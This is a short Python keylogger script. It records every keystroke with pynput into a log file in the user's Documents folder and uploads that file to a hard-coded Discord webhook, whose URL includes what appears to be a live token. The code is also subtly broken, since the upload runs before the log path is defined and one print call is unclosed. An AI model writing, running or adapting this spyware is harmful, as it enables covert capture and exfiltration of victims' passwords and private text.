import threading
from pynput import keyboard
import logging
import os
import requests

webhook_url = "https://discord.com/api/webhooks/1492691605797208195/uYQbzEHYNC2HQWk82m_c4Iw6Hea4geUuw-MaoErBZeCqda2xhpKmzs2lRRvZdx41aT1-"

with open(log_file, 'rb') as f:
    files = {'file': (os.path.basename(log_file), f)}
    payload = {'content': 'New keylog data received!'}
    response = requests.post(webhook_url, data=payload, files=files)

if response.status_code == 204:
    print("Log file sent successfully!")
else:
    print(f"Failed to send file. Status code: {response.status_code}"

# Ensure log file path is correct
desktop_path = os.path.join(os.path.expanduser("~"), "Documents")
log_file = os.path.join(desktop_path, "log.txt")

# Setup logging
logging.basicConfig(
    filename=log_file,
    level=logging.INFO,
    format='%(asctime)s: %(message)s',
    encoding='utf-8'  # Prevent encoding errors
)

def on_press(key):
    try:
        logging.info(f"Key pressed: {key.char}")
    except AttributeError:
        logging.info(f"Special key pressed: {key}")

def start_keylogger():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

def main():
    print(f"{log_file}")
    start_keylogger()

if __name__ == "__main__":
    main()   
